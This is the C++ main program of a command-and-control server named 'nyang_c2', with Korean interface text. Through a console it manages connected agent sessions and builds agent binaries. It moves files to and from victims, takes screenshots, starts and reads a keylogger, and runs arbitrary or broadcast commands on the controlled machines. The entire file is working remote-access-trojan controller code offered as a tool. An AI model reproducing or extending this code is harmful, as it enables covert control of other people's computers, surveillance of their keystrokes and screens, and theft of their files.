#include "network.hpp"
#include "ui.hpp"
#include "builder.hpp"
#include <iostream>
#include <string>
#include <sstream>
#include <thread>
#include <chrono>

int main(int argc, char** argv) {
    std::cout << "\033[2J\033[H";
    C2UI::print_logo();
    int port = 0;
    if (argc > 1) {
        port = std::stoi(argv[1]);
    } else {
        std::cout << "[*] 바인딩할 서버 포트를 입력하세요 (기본값 : 8080) : ";
        std::string port_str;
        std::getline(std::cin, port_str);
        if (port_str.empty()) port = 8080;
        else port = std::stoi(port_str);
    }
    C2Network c2_server;
    if (!c2_server.start_server(port)) {
        std::cerr << "[!] 포트 " << port << " 번으로 서버를 시작할 수 없습니다.\n";
        return 1;
    }

    std::cout << "[+] C2 대기 서버가 포트 " << port << " 번에서 정상 가동되었습니다.\n";
    std::cout << "[*] 도움말을 확인하려면 'help'를 입력하세요.\n\n";

    std::string input;
    while (true) {
        std::cout << "\033[1;32mnyang_c2>\033[0m ";
        if (!std::getline(std::cin, input)) break;
        if (input == "exit") break;
        if (input == "help") {
            C2UI::show_lobby_help();
            continue;
        }
        if (input == "sessions" || input == "list") {
            C2UI::render_dashboard(c2_server.get_sessions());
            continue;
        }
        if (input.rfind("build", 0) == 0) {
            AgentBuilder::generate_agent_binary(input);
            continue;
        }
        int target_idx = -1;
        if (input.rfind("sessions -i ", 0) == 0) {
            target_idx = std::stoi(input.substr(12)) - 1;
        } else {
            bool is_num = !input.empty();
            for (char c : input) if (!std::isdigit(c)) is_num = false;
            if (is_num) target_idx = std::stoi(input) - 1;
        }
        if (target_idx >= 0) {
            auto sessions = c2_server.get_sessions();
            if (target_idx < (int)sessions.size() && sessions[target_idx].is_alive) {
                std::cout << "\n\033[1;35m[*] [" << sessions[target_idx].ip << "] 세션 제어 모드에 진입했습니다. (로비 이동 : back)\033[0m\n";

                std::string agent_cmd;
                while (true) {
                    std::cout << "\033[1;33m[Agent-" << (target_idx + 1) << "]>\033[0m ";
                    if (!std::getline(std::cin, agent_cmd)) break;

                    if (agent_cmd == "back") {
                        std::cout << "[*] 메인 로비로 복귀합니다.\n\n";
                        break;
                    }
                    if (agent_cmd == "help") {
                        C2UI::show_session_help();
                        continue;
                    }
                    if (agent_cmd.empty()) continue;

                    std::istringstream iss(agent_cmd);
                    std::string cmd, p1, p2;
                    iss >> cmd >> p1 >> p2;
                    if (cmd == "upload" && !p1.empty() && !p2.empty()) {
                        if (!c2_server.send_file_to(target_idx, p1, p2)) std::cout << "[!] 파일 업로드 요청 실패\n";
                    } else if (cmd == "download" && !p1.empty() && !p2.empty()) {
                        if (!c2_server.request_file_from(target_idx, p1, p2)) std::cout << "[!] 파일 다운로드 요청 실패\n";
                    } else if (cmd == "screenshot") {
                        c2_server.request_screenshot(target_idx);
                    } else if (cmd == "keylog_start") {
                        c2_server.send_keylog_start(target_idx);
                    } else if (cmd == "keylog_stop") {
                        c2_server.send_keylog_stop(target_idx);
                    } else if (cmd == "keylog_view") {
                        c2_server.send_keylog_view(target_idx);
                    } else if (cmd == "remove") {
                        c2_server.remove_session(target_idx);
                        std::cout << "[*] 에이전트가 목록에서 제거되었습니다.\n";
                        break;
                    } else {
                        c2_server.send_command_to(target_idx, agent_cmd);
                        std::this_thread::sleep_for(std::chrono::milliseconds(200));
                    }
                }
                continue;
            } else {
                std::cout << "[!] 유효하지 않거나 연결이 해제된 에이전트 번호입니다.\n";
                continue;
            }
        }
        if (!input.empty()) {
            std::cout << "[*] 전체 에이전트 브로드캐스트 전송 : " << input << "\n";
            c2_server.broadcast_command(input);
        }
    }
    std::cout << "[*] C2 서버를 종료합니다...\n";
    c2_server.stop_server();
    return 0;
}